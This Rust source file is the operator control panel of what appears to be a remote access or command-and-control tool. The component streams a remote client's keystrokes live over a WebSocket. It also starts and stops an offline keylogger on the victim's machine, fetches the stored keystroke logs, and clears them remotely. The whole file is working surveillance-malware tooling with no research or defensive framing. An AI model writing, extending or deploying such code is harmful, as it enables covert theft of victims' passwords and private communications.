use crate::auth_state::AuthState;
use crate::views::{CONTROLS_CSS, MAIN_CSS};
use dioxus::prelude::*;
use futures_util::StreamExt;
use shared::models::keylogger::KeyloggerAction;
use std::time::Duration;

#[derive(serde::Deserialize)]
struct ResultItem {
    status: String,
    data: Option<Vec<u8>>,
}

#[derive(serde::Deserialize)]
struct ResultsResponse {
    results: Vec<ResultItem>,
}

#[component]
pub fn Keylogger(hwid: String) -> Element {
    let auth = use_context::<AuthState>();
    let mut is_live_streaming = use_signal(|| false);
    let mut is_offline_recording = use_signal(|| false);
    let mut keystrokes_stream = use_signal(|| String::new());
    let mut fetched_offline_logs = use_signal(|| String::new());
    let mut is_fetching_logs = use_signal(|| false);
    let mut ws_connected = use_signal(|| false);
    let mut ws_reconnect_trigger = use_signal(|| 0);
    
    // Auto-scroll the text area using a little javascript
    let _ = dioxus::prelude::document::eval(
        r#"
        if (window.__klScrollInterval) clearInterval(window.__klScrollInterval);
        window.__klScrollInterval = setInterval(() => {
            const ta = document.getElementById('keylogger-live-textarea');
            if (ta && ta.dataset.autoscroll === 'true') {
                ta.scrollTop = ta.scrollHeight;
            }
        }, 100);
        "#
    );

    let ws_hwid_effect = hwid.clone();
    let ws_auth_effect = auth.clone();

    // WebSocket for Live Streaming
    use_effect(move || {
        ws_reconnect_trigger(); // Dependency tracking
        if !is_live_streaming() {
            let _ = dioxus::prelude::document::eval("if (window.__klCleanup) window.__klCleanup();");
            ws_connected.set(false);
            return;
        }

        let api_url = AuthState::api_url();
        let ws_url = api_url.replace("http://", "ws://").replace("https://", "wss://");
        let token = ws_auth_effect.token.read().clone().unwrap_or_default();
        let hwid_url = format!("{ws_url}/api/clients/{ws_hwid_effect}/keylogger/ws?token={token}");

        let js_code = format!(
            r#"
            console.log("[Keylogger] Connecting to WS:", "{hwid_url}");
            
            let ws;
            try {{
                ws = new WebSocket("{hwid_url}");
            }} catch (e) {{
                console.error("[Keylogger] WS creation failed:", e);
                dioxus.send(JSON.stringify({{ type: "error", message: e.message || "Failed to create socket" }}));
                return;
            }}
            
            ws.onopen = () => {{
                console.log("[Keylogger] WS connected");
                dioxus.send(JSON.stringify({{ type: "connected" }}));
            }};
            
            ws.onmessage = (event) => {{
                dioxus.send(JSON.stringify({{ type: "message", text: event.data }}));
            }};
            
            ws.onclose = (event) => {{
                console.log("[Keylogger] WS closed");
                dioxus.send(JSON.stringify({{ type: "disconnected" }}));
            }};
            
            ws.onerror = (err) => {{
                console.error("[Keylogger] WS error:", err);
                dioxus.send(JSON.stringify({{ type: "error" }}));
            }};
            
            window.__klCleanup = () => {{
                if (ws) ws.close();
                window.__klCleanup = null;
            }};
            "#
        );

        let mut ev = dioxus::prelude::document::eval(&js_code);

        spawn(async move {
            while let Ok(msg_val) = ev.recv::<serde_json::Value>().await {
                if let Some(msg_str) = msg_val.as_str() {
                    if let Ok(parsed) = serde_json::from_str::<serde_json::Value>(msg_str) {
                        if let Some(msg_type) = parsed.get("type") {
                            match msg_type.as_str() {
                                Some("connected") => ws_connected.set(true),
                                Some("disconnected") | Some("error") => ws_connected.set(false),
                                Some("message") => {
                                    if let Some(text) = parsed.get("text").and_then(|t| t.as_str()) {
                                        keystrokes_stream.with_mut(|s| s.push_str(text));
                                    }
                                }
                                _ => {}
                            }
                        }
                    }
                }
            }
        });
    });

    use_drop(move || {
        let _ = dioxus::prelude::document::eval(
            r#"
            if (window.__klCleanup) window.__klCleanup();
            if (window.__klScrollInterval) {
                clearInterval(window.__klScrollInterval);
                window.__klScrollInterval = null;
            }
            "#
        );
    });

    let hwid_for_coroutine = hwid.clone();
    let action_sender = use_coroutine(move |mut rx: UnboundedReceiver<KeyloggerAction>| {
        let auth = auth.clone();
        let hwid = hwid_for_coroutine.clone();
        async move {
            let api_url = AuthState::api_url();
            while let Some(action) = rx.next().await {
                if let Some(client) = auth.api_client() {
                    let _ = client
                        .post(format!("{}/api/clients/{}/keylogger", api_url, hwid))
                        .json(&action)
                        .send()
                        .await;
                }
            }
        }
    });

    let fetch_logs = move |_| {
        let hwid_clone = hwid.clone();
        let api_url = AuthState::api_url();
        is_fetching_logs.set(true);
        action_sender.send(KeyloggerAction::FetchOfflineLogs);

        let auth = auth.clone();
        spawn(async move {
            let mut found = false;
            if let Some(client) = auth.api_client() {
                // Poll for the result
                for _ in 0..10 {
                    tokio::time::sleep(Duration::from_secs(2)).await;
                    if let Ok(resp) = client.get(format!("{}/api/clients/{}/results?plugin_id=8", api_url, hwid_clone)).send().await {
                        if let Ok(results) = resp.json::<ResultsResponse>().await {
                            if let Some(res) = results.results.first() {
                                if res.status == "success" {
                                    if let Some(data) = &res.data {
                                        if let Ok(shared::models::keylogger::KeyloggerResponse::OfflineLogsFetched { data: log_data }) = bincode::deserialize(data) {
                                            if let Ok(text) = String::from_utf8(log_data) {
                                                fetched_offline_logs.set(text);
                                                found = true;
                                                break;
                                            }
                                        }
                                    }
                                }
                            }
                        }
                    }
                }
            }
            if !found {
                fetched_offline_logs.set("Timed out waiting for offline logs. The client may be sleeping (high jitter). Please try fetching again later.".to_string());
            }
            is_fetching_logs.set(false);
        });
    };


    rsx! {
        document::Link { rel: "stylesheet", href: MAIN_CSS }
        document::Link { rel: "stylesheet", href: CONTROLS_CSS }
        div { class: "app-container",
            div { class: "panel", style: "height: 100vh; display: flex; flex-direction: column; padding: 20px;",
                // Header
                div { class: "header-container", style: "margin-bottom: 20px;",
                    div {
                        h2 { class: "panel-title", "Live Keylogger" }
                        p { class: "panel-subtitle", "Stream keystrokes in real-time or manage the offline logger." }
                    }
                    div {
                        span { class: if ws_connected() { "status-badge success" } else { "status-badge error" },
                            { if ws_connected() { "WebSocket Connected" } else { "WebSocket Disconnected" } }
                        }
                    }
                }

                // Controls Row
                div { class: "controls-row", style: "margin-bottom: 20px; display: flex; gap: 10px; flex-wrap: wrap;",
                    div { class: "control-group",
                        h3 { "Online Stream" }
                        div { class: "button-group",
                            button {
                                class: if is_live_streaming() { "btn danger" } else { "btn success" },
                                onclick: move |_| {
                                    let new_state = !is_live_streaming();
                                    is_live_streaming.set(new_state);
                                    if new_state {
                                        action_sender.send(KeyloggerAction::Start);
                                    } else {
                                        action_sender.send(KeyloggerAction::Stop);
                                    }
                                },
                                { if is_live_streaming() { "Stop Live Stream" } else { "Start Live Stream" } }
                            }
                            button {
                                class: "btn outline",
                                onclick: move |_| keystrokes_stream.set(String::new()),
                                "Clear Viewer"
                            }
                        }
                    }
                    div { class: "control-group",
                        h3 { "Offline Logger" }
                        div { class: "button-group",
                            button {
                                class: if is_offline_recording() { "btn danger" } else { "btn primary" },
                                onclick: move |_| {
                                    let new_state = !is_offline_recording();
                                    is_offline_recording.set(new_state);
                                    if new_state {
                                        action_sender.send(KeyloggerAction::StartOffline);
                                    } else {
                                        action_sender.send(KeyloggerAction::StopOffline);
                                    }
                                },
                                { if is_offline_recording() { "Stop Offline Logger" } else { "Start Offline Logger" } }
                            }
                            button {
                                class: "btn warning",
                                disabled: is_fetching_logs(),
                                onclick: fetch_logs,
                                { if is_fetching_logs() { "Fetching..." } else { "Fetch Offline Logs" } }
                            }
                            button {
                                class: "btn danger",
                                onclick: move |_| {
                                    action_sender.send(KeyloggerAction::ClearOfflineLogs);
                                    fetched_offline_logs.set(String::new());
                                },
                                "Clear Remote Logs"
                            }
                        }
                    }
                }

                // Main Content Split
                div { style: "display: flex; gap: 20px; flex: 1; min-height: 0;",
                    // Live Stream Area
                    div { style: "flex: 1; display: flex; flex-direction: column;",
                        h3 { style: "margin-bottom: 10px; font-size: 14px; color: var(--text-secondary);", "Live Stream" }
                        textarea {
                            id: "keylogger-live-textarea",
                            class: "terminal-textarea",
                            style: "flex: 1; resize: none; background: #0f111a; color: #a6accd; font-family: 'JetBrains Mono', monospace; padding: 15px; border-radius: 8px; border: 1px solid var(--border-color);",
                            readonly: true,
                            "data-autoscroll": "true",
                            value: "{keystrokes_stream}",
                            placeholder: "Waiting for keystrokes..."
                        }
                    }

                    // Offline Logs Area (Conditionally visible)
                    if !fetched_offline_logs().is_empty() {
                        div { style: "flex: 1; display: flex; flex-direction: column;",
                            div { style: "display: flex; justify-content: space-between; align-items: center; margin-bottom: 10px;",
                                h3 { style: "font-size: 14px; color: var(--text-secondary);", "Fetched Offline Logs" }
                                button {
                                    class: "btn sm outline",
                                    onclick: move |_| fetched_offline_logs.set(String::new()),
                                    "Close Viewer"
                                }
                            }
                            textarea {
                                class: "terminal-textarea",
                                style: "flex: 1; resize: none; background: #1a1525; color: #fbbf24; font-family: 'JetBrains Mono', monospace; padding: 15px; border-radius: 8px; border: 1px solid var(--border-color);",
                                readonly: true,
                                value: "{fetched_offline_logs}"
                            }
                        }
                    }
                }
            }
        }
    }
}
